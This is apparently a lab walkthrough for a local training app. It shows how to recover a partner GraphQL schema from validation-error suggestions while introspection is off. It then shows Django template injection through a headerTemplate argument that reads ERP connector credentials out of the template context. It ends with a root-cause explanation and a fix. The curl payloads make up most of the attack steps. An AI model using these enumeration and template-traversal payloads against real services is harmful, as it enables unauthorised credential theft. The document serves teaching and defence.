# Walkthrough: Partner GraphQL, introspection is off, suggestions are not (GQL-04)

**Engine:** Django 5.2.19 templates on Python 3.12 (worker `api-gql-layout`) · **Account:** `leo.martins` ·
**API:** GraphQL, `http://127.0.0.1:8580/graphql/partner`

## 1. The partner endpoint

Sign in as `leo.martins` and copy the key from **My account → API access**. The Developers page, under
*GraphQL API*, says: *Partner portals that show NexaFlow reports in their own branding use
`/graphql/partner`. Its schema is part of the partner onboarding pack, so that endpoint does not answer
introspection queries.* It doesn't:

```bash
curl -s http://127.0.0.1:8580/graphql/partner -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ __schema { queryType { fields { name } } } }"}' | jq -c '.errors[0]'
```

```json
{"message":"GraphQL introspection has been disabled, but the requested query contained the field '__schema'.","locations":[{"line":1,"column":3}],"extensions":{"code":"GRAPHQL_VALIDATION_FAILED"}}
```

## 2. Let validation describe the schema

Introspection is a query; validation runs on every query. Send a field you know from `/graphql` (the report
builder's `reportPreview`) and read the error:

```bash
curl -s http://127.0.0.1:8580/graphql/partner -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ reportPreview(id: \"UmVwb3J0OjE=\") { html } }"}' | jq -r '.errors[].message'
```

```
Cannot query field 'reportPreview' on type 'Query'. Did you mean 'reportHeader'?
```

Asking for `reportHeader` without arguments names the one it needs:

```bash
curl -s http://127.0.0.1:8580/graphql/partner -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ reportHeader { title } }"}' | jq -r '.errors[].message'
```

```
Argument 'Query.reportHeader(reportId:)' of type 'ID!' is required, but it was not provided.
```

Arguments get suggestions too. `reportPreview` had a title argument (`titleTemplate`, see GQL-01):

```bash
curl -s http://127.0.0.1:8580/graphql/partner -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ reportHeader(reportId: \"UmVwb3J0OjE=\", titleTemplate: \"x\") { title } }"}' | jq -r '.errors[].message'
```

```
Unknown argument 'titleTemplate' on field 'Query.reportHeader'. Did you mean 'headerTemplate'?
```

Fields of the result work the same way (`titleHtml` → *Did you mean 'title'?*, `layoutName` → `layout`,
`report` → `reportId`), and `html` is accepted as on `reportPreview`. The normal header of report 1:

```bash
curl -s http://127.0.0.1:8580/graphql/partner -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ reportHeader(reportId: \"UmVwb3J0OjE=\") { reportId title layout html } }"}'
```

```json
{"data":{"reportHeader":{"reportId":"UmVwb3J0OjE=","title":"Aged receivables","layout":"Standard header","html":"<h1>Aged receivables</h1>\n<p class=\"meta\">Kestrel Ridge Distribution Ltd · December 2026 · 58 rows</p>"}}}
```

## 3. A header of your own

The header is a report layout. The layout editor in NexaFlow (**Reports**, a layout) lists its values:
`{{ report.title }}`, `{{ report.period }}`, …, `{{ org.name }}`, `{{ org.legal_name }}`, `{{ org.website }}`.
Send one in `headerTemplate`, with a Django filter (`add`) and the `org` object itself:

```bash
curl -s http://127.0.0.1:8580/graphql/partner -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ reportHeader(reportId: \"UmVwb3J0OjE=\", headerTemplate: \"<h1>{{ report.title }}</h1> {{ 7|add:7 }} {{ org }}\") { layout html } }"}'
```

```json
{"data":{"reportHeader":{"layout":"custom","html":"<h1>Aged receivables</h1> 14 Kestrel Ridge Distribution Ltd"}}}
```

`{{ 7|add:7 }}` works, while `{{ 7*7 }}` is refused (*The template could not be rendered.*, `RENDER_FAILED`):
Django templates. They cannot run code, but they print any attribute or key of what they are given.

## 4. Walk the context

```bash
curl -s http://127.0.0.1:8580/graphql/partner -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ reportHeader(reportId: \"UmVwb3J0OjE=\", headerTemplate: \"{{ org.settings }} | {{ org.settings.connectors }}\") { html } }"}'
```

```json
{"data":{"reportHeader":{"html":"en-GB, Europe/London, GBP | {&#x27;erp&#x27;: &lt;Connector: SAP S/4HANA Cloud (connected)&gt;, &#x27;crm&#x27;: &lt;Connector: HubSpot (connected)&gt;}"}}}
```

The organisation's settings hold the workspace's integration connectors. A connector carries its credentials:

```bash
curl -s http://127.0.0.1:8580/graphql/partner -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ reportHeader(reportId: \"UmVwb3J0OjE=\", headerTemplate: \"{{ org.settings.connectors.erp.credentials }}\") { html } }"}'
```

```json
{"data":{"reportHeader":{"html":"{&#x27;client_id&#x27;: &#x27;krd-partner-portal&#x27;, &#x27;api_key&#x27;: &#x27;erp-92dde4dff651a7ea74d8acf4&#x27;}"}}}
```

## 5. Disclose the ERP key

```bash
curl -s http://127.0.0.1:8580/graphql/partner -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ reportHeader(reportId: \"UmVwb3J0OjE=\", headerTemplate: \"{{ org.settings.connectors.erp.credentials.api_key }}\") { html } }"}'
```

```json
{"data":{"reportHeader":{"html":"erp-92dde4dff651a7ea74d8acf4"}}}
```

The lab page reports *The api.gql.layout output disclosed the ERP integration key held in the template
context*. The key changes with every reset.

## 6. Why it works

`resolve_report_header()` loads the saved report and sends `headerTemplate` with the report's display fields to
the reporting service (`api.gql.layout`). `vulnerable_render()` renders it with `Engine(autoescape=True)` and a
context holding the live `Organisation` object; its `settings.connectors` are `Connector` objects that keep
their credentials. Django's template language reads attributes and dictionary keys by name, so any path the
header names is printed. Turning introspection off removed the documentation of `reportHeader`, not the field,
and the validation errors still give its name and arguments.

## 7. The fix

Switch to the patched build and repeat steps 4 and 5:

```json
{"data":{"reportHeader":{"html":"{&#x27;locale&#x27;: &#x27;en-GB&#x27;, &#x27;timezone&#x27;: &#x27;Europe/London&#x27;, &#x27;currency&#x27;: &#x27;GBP&#x27;} | "}}}
{"data":{"reportHeader":{"html":""}}}
```

`secure_render()` renders the header with a flat view model: the report's display fields and the organisation's
name, legal name, website and a settings dictionary of locale, timezone and currency. There are no connectors
and no credentials to reach, and a normal header (`<h1>{{ report.title }}</h1><p>{{ org.name }}</p>`) renders
as before. Treat every field of a GraphQL schema as public: disabling introspection, or even suggestions, is
not access control.
